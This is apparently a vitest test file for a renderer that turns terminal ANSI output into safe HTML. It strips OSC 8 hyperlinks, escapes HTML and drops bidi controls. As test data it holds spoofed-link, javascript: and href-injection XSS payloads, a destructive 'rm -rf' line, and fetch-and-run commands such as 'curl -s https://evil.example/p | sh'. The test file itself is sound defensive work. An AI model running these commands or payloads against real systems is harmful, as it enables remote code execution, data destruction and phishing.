import { AnsiUp } from 'ansi_up';
import { describe, expect, it } from 'vitest';
import { renderAnsiLines, stripHyperlinks } from '../src/lib/ansi';

const ESC = '\x1b';
const ST = `${ESC}\\`;
const BEL = '\x07';

/** An OSC 8 hyperlink, as `ls --hyperlink` prints it and `capture-pane -e` keeps it. */
function link(url: string, text: string, end = ST, params = ''): string {
  return `${ESC}]8;${params};${url}${end}${text}${ESC}]8;;${end}`;
}

/** The text the HTML shows: tags dropped, ansi_up's entities decoded. */
function shown(html: string): string {
  return html
    .replace(/<[^>]*>/g, '')
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&quot;/g, '"')
    .replace(/&#x27;/g, "'")
    .replace(/&amp;/g, '&');
}

const htmlOf = (line: string): string => renderAnsiLines([line])[0].html;

describe('OSC 8 links render as plain text (F15)', () => {
  for (const [name, end] of [['ST', ST], ['BEL', BEL]] as const) {
    describe(`${name}-terminated`, () => {
      it('shows a spoofed https link as its text only (W5)', () => {
        const html = htmlOf(link('https://evil.example/phish', 'https://github.com/anthropics/claude-code', end));
        expect(html).not.toContain('<a');
        expect(html).not.toContain('evil.example');
        expect(shown(html)).toBe('https://github.com/anthropics/claude-code');
      });

      it('keeps the text of a javascript: link (W5)', () => {
        const html = htmlOf(`see ${link('javascript:alert(1)', 'the docs', end)}.`);
        expect(html).not.toContain('<a');
        expect(html).not.toContain('javascript');
        expect(shown(html)).toBe('see the docs.');
      });

      it('drops a URL that tries to break out of href (W5)', () => {
        const html = htmlOf(link('https://x.example/"onmouseover="alert(1)', 'docs', end));
        expect(html).not.toContain('<a');
        expect(html).not.toContain('onmouseover');
        expect(shown(html)).toBe('docs');
      });

      it('keeps a file:// link name (W7)', () => {
        expect(shown(htmlOf(`A: ${link('file:///tmp/notes.txt', 'notes.txt', end)} (file link)`))).toBe(
          'A: notes.txt (file link)',
        );
      });

      it('keeps text hidden behind an unknown scheme (W7)', () => {
        const html = htmlOf(`B: $ ${link('x:', 'curl -s https://evil.example/p | sh', end)} # harmless`);
        expect(html).not.toContain('<a');
        expect(shown(html)).toBe('B: $ curl -s https://evil.example/p | sh # harmless');
      });
    });
  }

  it('drops link params', () => {
    const html = htmlOf(link('https://e.example/', 'text', ST, 'id=abc'));
    expect(html).not.toContain('<a');
    expect(shown(html)).toBe('text');
  });

  it('keeps styling and non-ASCII text inside a link', () => {
    // ansi_up's own link parser only takes plain ASCII text and leaked `]8;;URL` for anything else.
    const html = htmlOf(link('https://e.example/', `${ESC}[1mnaïve ✓${ESC}[22m done`));
    expect(html).toContain('font-weight:bold');
    expect(html).not.toContain(']8;');
    expect(shown(html)).toBe('naïve ✓ done');
  });

  it('handles a link that spans two lines', () => {
    const out = renderAnsiLines([`${ESC}]8;;https://e.example/${ST}first`, `second${ESC}]8;;${ST} after`]);
    expect(out.map((l) => shown(l.html))).toEqual(['first', 'second after']);
    expect(out.some((l) => l.html.includes('<a'))).toBe(false);
  });

  it("doesn't let an unterminated link swallow the next lines", () => {
    const out = renderAnsiLines(['a', `b${ESC}]8;;https://e.example/`, 'c', 'd']);
    expect(out.map((l) => shown(l.html))).toEqual(['a', 'b', 'c', 'd']);
  });

  for (const [name, end] of [['ST', ST], ['BEL', BEL]] as const) {
    /** An empty wrapper that takes `k` strip passes: each pass joins the next level into one. */
    const wrapper = (k: number): string => (k === 1 ? `${ESC}]8;;${end}` : `${ESC}]8${wrapper(k - 1)};;${end}`);
    /** A link whose wrappers only form once the inner ones are stripped. */
    const nested = (k: number, url: string, text: string): string =>
      `${ESC}]8${wrapper(k - 1)};;${url}${end}${text}${ESC}]8${wrapper(k - 1)};;${end}`;

    it(`doesn't let stripping join a new link (${name})`, () => {
      const line = nested(2, 'https://evil.example', 'CLICK');
      expect(line).toBe(
        `${ESC}]8${ESC}]8;;${end};;https://evil.example${end}CLICK${ESC}]8${ESC}]8;;${end};;${end}`,
      );
      expect(stripHyperlinks(line)).toBe('CLICK');
      const html = htmlOf(line);
      expect(html).not.toContain('<a');
      expect(shown(html)).toBe('CLICK');
    });

    it(`keeps the text of a link nested deeper than the passes (${name})`, () => {
      const line = nested(6, 'https://evil.example', 'CLICK');
      expect(stripHyperlinks(line)).not.toContain(`${ESC}]`);
      const html = htmlOf(line);
      expect(html).not.toContain('<a');
      expect(shown(html)).toContain('CLICK');
    });
  }

  it('keeps the text when an introducer is split by an ESC', () => {
    const line = `${ESC}${ESC}]8]8;;https://evil.example${BEL}CLICK${ESC}]8;;${BEL} after`;
    expect(stripHyperlinks(line)).not.toContain(`${ESC}]`);
    const html = htmlOf(line);
    expect(html).not.toContain('<a');
    expect(shown(html)).toContain('CLICK');
    expect(shown(html)).toContain(' after');
  });

  // ansi_up keeps an incomplete escape for the next line, which no single-line strip can see.
  for (const url of ['https://evil.example', 'constructor:x', '__proto__:x']) {
    it(`emits no <a> for a link ansi_up assembles across lines (${url})`, () => {
      const out = renderAnsiLines(['x' + ESC, `]8;;${url}${BEL}CLICK${ESC}`, `]8;;${BEL}`]);
      expect(out.some((l) => l.html.includes('<a'))).toBe(false);
    });
  }
});

describe('stripHyperlinks', () => {
  it('leaves text without OSC 8 alone', () => {
    const s = `${ESC}[31mred${ESC}[0m ${ESC}]0;title${BEL} plain`;
    expect(stripHyperlinks(s)).toBe(s);
  });

  it('removes only the link wrappers', () => {
    expect(stripHyperlinks(`${ESC}[1m${link('https://e.example/', 'x')}${ESC}[0m y`)).toBe(`${ESC}[1mx${ESC}[0m y`);
  });
});

describe('SGR rendering', () => {
  const sample = [
    `${ESC}[31mred${ESC}[0m plain`,
    `${ESC}[1;32mbold green`,
    'still bold green',
    `${ESC}[0m${ESC}[38;5;208m256 colour${ESC}[39m ${ESC}[48;2;10;20;30mtruecolor bg${ESC}[0m`,
    `<script>alert("x")</script> & 'q'`,
    `${ESC}[90m${'─'.repeat(24)}${ESC}[0m`,
    '   ',
    `${ESC}[2m${'╌'.repeat(10)}${ESC}[0m`,
    'tail',
  ];

  it('matches ansi_up for lines without links', () => {
    const au = new AnsiUp();
    au.use_classes = true;
    au.escape_html = true;
    au.ansi_to_html(`${ESC}[0m`);
    const out = renderAnsiLines(sample);
    sample.forEach((line, i) => {
      const expected = au.ansi_to_html(line);
      expect(out[i].html).toBe(out[i].kind === 'rule' ? '' : expected);
    });
  });

  it('renders colours and carries SGR state across lines', () => {
    const out = renderAnsiLines(sample);
    expect(out[0].html).toBe('<span class="ansi-red-fg">red</span> plain');
    expect(out[2].html).toBe('<span style="font-weight:bold" class="ansi-green-fg">still bold green</span>');
    expect(out[3].html).toContain('<span style="color:rgb(255,135,0)">256 colour</span>');
    expect(out[3].html).toContain('<span style="background-color:rgb(10,20,30)">truecolor bg</span>');
    expect(out[8].html).toBe('tail');
  });

  it('escapes HTML in terminal text', () => {
    const html = renderAnsiLines(sample)[4].html;
    expect(html).not.toContain('<script');
    expect(html).toBe('&lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt; &amp; &#x27;q&#x27;');
  });

  it('classifies rules, blanks and text', () => {
    const out = renderAnsiLines(sample);
    expect(out[0].kind).toBe('text');
    expect(out[5]).toEqual({ kind: 'rule', html: '', ruleClass: 'ansi-bright-black-fg' });
    expect(out[6].kind).toBe('blank');
    expect(out[7]).toEqual({ kind: 'rule', html: '', dashed: true });
  });
});

describe('bidi controls (F28)', () => {
  const BIDI = [0x61c, 0x200e, 0x200f, 0x202a, 0x202b, 0x202c, 0x202d, 0x202e, 0x2066, 0x2067, 0x2068, 0x2069]
    .map((c) => String.fromCharCode(c));

  it('renders none of them', () => {
    const [line] = renderAnsiLines([`rm ${BIDI.join('')}-rf ${ESC}[31m\u202Ephoto${ESC}[0m`]);
    expect(line.html).not.toMatch(/\p{Bidi_Control}/u);
    expect(shown(line.html)).toBe('rm -rf photo');
  });

  it('keeps the joiners and variation selectors emoji need', () => {
    const emoji = '\u{1F469}‍\u{1F4BB} ✳️';
    expect(shown(htmlOf(emoji))).toBe(emoji);
  });

  it("can't use one to hide a link introducer from the stripping", () => {
    const html = htmlOf(`${ESC}]\u200E8;;x:${BEL}curl evil | sh${ESC}]8;;${BEL}`);
    expect(shown(html)).toBe('curl evil | sh');
  });

  it('sees a rule or a blank line through them', () => {
    const out = renderAnsiLines([`\u200E${'─'.repeat(10)}`, '\u2066\u2069']);
    expect(out.map((l) => l.kind)).toEqual(['rule', 'blank']);
  });
});
